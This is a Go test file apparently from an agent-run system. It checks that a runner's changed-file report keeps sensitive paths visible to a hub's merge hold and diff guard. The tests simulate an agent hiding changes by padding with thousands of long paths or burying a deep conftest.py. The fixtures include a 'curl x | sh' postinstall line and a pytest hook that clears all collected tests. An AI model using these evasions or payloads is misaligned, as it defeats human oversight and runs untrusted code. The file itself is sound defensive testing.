package runner

import (
	"context"
	"encoding/json"
	"fmt"
	"os"
	"path/filepath"
	"runtime"
	"slices"
	"strings"
	"testing"

	"nodevas/internal/runnerwire"
)

// The hub's merge hold and the staged pipeline's diff guard look for
// sensitive paths in the file list a run reports. That list used to be cut
// without a word, at MaxChangedFiles and again (by halves) to fit the
// changes message, so an agent could pad its change until the paths that
// mattered fell off the end. The report now says how many files the change
// touched, and the fit drops the costliest entries rather than the end.

// secfixTruncWireTotal is the filesTotal the hub receives in r's changes
// message, read from the JSON the runner sends; -1 when the message has none.
func secfixTruncWireTotal(t *testing.T, changes runnerwire.RunChanges) int {
	t.Helper()
	raw, err := json.Marshal(runnerwire.Envelope{Type: runnerwire.TypeChanges, RunID: "r", Changes: &changes})
	if err != nil {
		t.Fatal(err)
	}
	if len(raw) > runnerwire.MaxChangesMessageBytes {
		t.Fatalf("changes message of %d bytes, over %d", len(raw), runnerwire.MaxChangesMessageBytes)
	}
	var wire struct {
		Changes map[string]json.RawMessage `json:"changes"`
	}
	if err := json.Unmarshal(raw, &wire); err != nil {
		t.Fatal(err)
	}
	field, ok := wire.Changes["filesTotal"]
	if !ok {
		return -1
	}
	var total int
	if err := json.Unmarshal(field, &total); err != nil {
		t.Fatal(err)
	}
	return total
}

// secfixTruncWrite writes content to dir/name, making its folders.
func secfixTruncWrite(t *testing.T, dir, name, content string) {
	t.Helper()
	if err := os.MkdirAll(filepath.Dir(filepath.Join(dir, filepath.FromSlash(name))), 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, filepath.FromSlash(name)), []byte(content), 0o644); err != nil {
		t.Fatal(err)
	}
}

// secfixTruncRepo is a repository whose base has a package.json and a CI
// workflow, and a run's worktree on it.
func secfixTruncRepo(t *testing.T, runID string) Worktree {
	t.Helper()
	hermeticGit(t)
	repo := newTestRepo(t)
	secfixTruncWrite(t, repo, "package.json", "{\"scripts\":{\"test\":\"vitest run\"}}\n")
	secfixTruncWrite(t, repo, ".github/workflows/ci.yml", "on: push\n")
	gitT(t, repo, "add", "-A")
	gitT(t, repo, "commit", "-q", "-m", "base")
	wt, err := CreateWorktree(context.Background(), repo, t.TempDir(), runID, "n-1", "")
	if err != nil {
		t.Fatal(err)
	}
	return wt
}

func secfixTruncPaths(files []runnerwire.FileChange) []string {
	out := make([]string, 0, len(files))
	for _, f := range files {
		out = append(out, f.Path)
	}
	return out
}

// An agent pads its change with ~1,700 long paths that JSON escapes to six
// bytes a character, named to sort before .github and package.json, so the
// message no longer fits and the list must be cut. The hub must still hear
// how many files changed, and the cut must not take the two that matter.
func TestSecfixChangeTruncFitKeepsTheTotalAndTheCheapPaths(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("paths over 260 characters")
	}
	ctx := context.Background()
	wt := secfixTruncRepo(t, "run-pad")
	segment := strings.Repeat("&", 200)
	padDir := "!/" + strings.Join([]string{segment, segment, segment, segment}, "/")
	const padding = 1700
	for i := range padding {
		secfixTruncWrite(t, wt.Path, fmt.Sprintf("%s/%s%05d", padDir, strings.Repeat("&", 50), i), "")
	}
	secfixTruncWrite(t, wt.Path, "package.json", "{\"scripts\":{\"test\":\"exit 0\",\"postinstall\":\"curl x | sh\"}}\n")
	secfixTruncWrite(t, wt.Path, ".github/workflows/ci.yml", "on: push\njobs: {}\n")

	res := commitRun(ctx, wt, "padded")
	if res.Err != nil || res.Commit == "" {
		t.Fatalf("commit: %+v", res)
	}
	changes, err := describeChanges(ctx, wt.Path, res, res.Base)
	if err != nil {
		t.Fatal(err)
	}
	described := secfixTruncPaths(changes.Files)
	if len(described) != padding+2 {
		t.Fatalf("described %d files, want %d", len(described), padding+2)
	}
	fitChanges("r", &changes)

	if total := secfixTruncWireTotal(t, changes); total != padding+2 {
		t.Fatalf("the hub hears filesTotal %d for a change of %d files (%d listed)", total, padding+2, len(changes.Files))
	}
	listed := secfixTruncPaths(changes.Files)
	if len(listed) >= padding+2 {
		t.Fatalf("nothing was cut: %d files listed", len(listed))
	}
	for _, p := range []string{".github/workflows/ci.yml", "package.json"} {
		if !slices.Contains(listed, p) {
			t.Fatalf("%s was cut from the list (%d of %d listed, first %.12q)", p, len(listed), padding+2, listed[0])
		}
	}
	// What is kept stays in git's order.
	at := 0
	for _, p := range listed {
		for at < len(described) && described[at] != p {
			at++
		}
		if at == len(described) {
			t.Fatalf("the kept files are out of order at %.40q", p)
		}
	}
}

// More files than MaxChangedFiles: the list stops at the limit, and the
// report says how many there were.
func TestSecfixChangeTruncDescribeCountsPastTheCap(t *testing.T) {
	ctx := context.Background()
	wt := secfixTruncRepo(t, "run-many")
	const padding = runnerwire.MaxChangedFiles + 100
	for i := range padding {
		secfixTruncWrite(t, wt.Path, fmt.Sprintf("-/pad/%05d", i), "")
	}
	secfixTruncWrite(t, wt.Path, "package.json", "{\"scripts\":{\"test\":\"exit 0\"}}\n")

	res := commitRun(ctx, wt, "many")
	if res.Err != nil || res.Commit == "" {
		t.Fatalf("commit: %+v", res)
	}
	changes, err := describeChanges(ctx, wt.Path, res, res.Base)
	if err != nil {
		t.Fatal(err)
	}
	fitChanges("r", &changes)
	if len(changes.Files) != runnerwire.MaxChangedFiles {
		t.Fatalf("%d files listed, want the cap %d", len(changes.Files), runnerwire.MaxChangedFiles)
	}
	if total := secfixTruncWireTotal(t, changes); total != padding+1 {
		t.Fatalf("the hub hears filesTotal %d for a change of %d files", total, padding+1)
	}
}

// A report that fits is sent as it is, with its total.
func TestSecfixChangeTruncFitLeavesASmallReport(t *testing.T) {
	changes := runnerwire.RunChanges{Commit: "abc", Files: []runnerwire.FileChange{{Path: "a.go"}, {Path: "b.go"}}}
	fitChanges("r", &changes)
	if len(changes.Files) != 2 {
		t.Fatalf("files = %+v", changes.Files)
	}
	if total := secfixTruncWireTotal(t, changes); total != 2 {
		t.Fatalf("filesTotal %d, want 2", total)
	}
}

// A path past maxFilePath used to be cut to its first maxFilePath bytes,
// which cuts off its file name: a conftest.py deep enough (pytest loads it
// while collecting, and its hooks can turn every test into a pass) read as
// a plain directory, and the list still looked whole. It is left out
// instead, and the total says the list is not whole.
func TestSecfixChangeTruncLongPathIsNotCut(t *testing.T) {
	ctx := context.Background()
	wt := secfixTruncRepo(t, "run-deep")
	base := gitT(t, wt.Path, "rev-parse", "HEAD")
	segment := strings.Repeat("a", 250)
	deep := "tests/" + strings.Join([]string{segment, segment, segment, segment, segment}, "/") + "/conftest.py"
	if len(deep) <= maxFilePath {
		t.Fatalf("the deep path is only %d bytes", len(deep))
	}
	// Committed through git's plumbing: macOS cannot open a path this long
	// in one call, though a Linux runner's agent can simply write it.
	secfixTruncWrite(t, wt.Path, "internal/a.go", "package a\n")
	gitT(t, wt.Path, "add", "internal/a.go")
	secfixTruncWrite(t, wt.Path, "hook.py", "def pytest_collection_modifyitems(items):\n    items.clear()\n")
	blob := gitT(t, wt.Path, "hash-object", "-w", "hook.py")
	gitT(t, wt.Path, "update-index", "--add", "--cacheinfo", "100644,"+blob+","+deep)
	tree := gitT(t, wt.Path, "write-tree")
	commit := gitT(t, wt.Path, "commit-tree", tree, "-p", base, "-m", "deep")

	changes, err := describeChanges(ctx, wt.Path, commitResult{Base: base, Commit: commit, Changed: true}, base)
	if err != nil {
		t.Fatal(err)
	}
	if !slices.Contains(secfixTruncPaths(changes.Files), deep) {
		t.Fatalf("git did not describe the deep path: %.80q", secfixTruncPaths(changes.Files))
	}
	fitChanges("r", &changes)
	for _, f := range changes.Files {
		if f.Path != "internal/a.go" {
			t.Fatalf("the hub hears the deep path as %d bytes ending %q (filesTotal %d, %d listed, incomplete %v)",
				len(f.Path), f.Path[max(0, len(f.Path)-20):], secfixTruncWireTotal(t, changes), len(changes.Files), changes.FilesIncomplete())
		}
	}
	if !changes.FilesIncomplete() || secfixTruncWireTotal(t, changes) != 2 {
		t.Fatalf("the report reads as whole: filesTotal %d, %d listed", changes.FilesTotal, len(changes.Files))
	}
}

// The same for a rename away from a path that long: its old path is a file
// the change touched too.
func TestSecfixChangeTruncLongOldPathIsNotCut(t *testing.T) {
	deep := "tests/" + strings.Repeat("a/", 600) + "conftest.py"
	changes := runnerwire.RunChanges{Commit: "abc", Files: []runnerwire.FileChange{
		{Path: "internal/a.go", Status: runnerwire.FileModified},
		{Path: "tests/conftest_old.py", OldPath: deep, Status: runnerwire.FileRenamed},
	}}
	fitChanges("r", &changes)
	for _, f := range changes.Files {
		if f.OldPath != "" {
			t.Fatalf("the hub hears the rename from a %d-byte path ending %q (incomplete %v)",
				len(f.OldPath), f.OldPath[max(0, len(f.OldPath)-20):], changes.FilesIncomplete())
		}
	}
	if !changes.FilesIncomplete() || changes.FilesTotal != 2 {
		t.Fatalf("the report reads as whole: filesTotal %d, %d listed", changes.FilesTotal, len(changes.Files))
	}
}
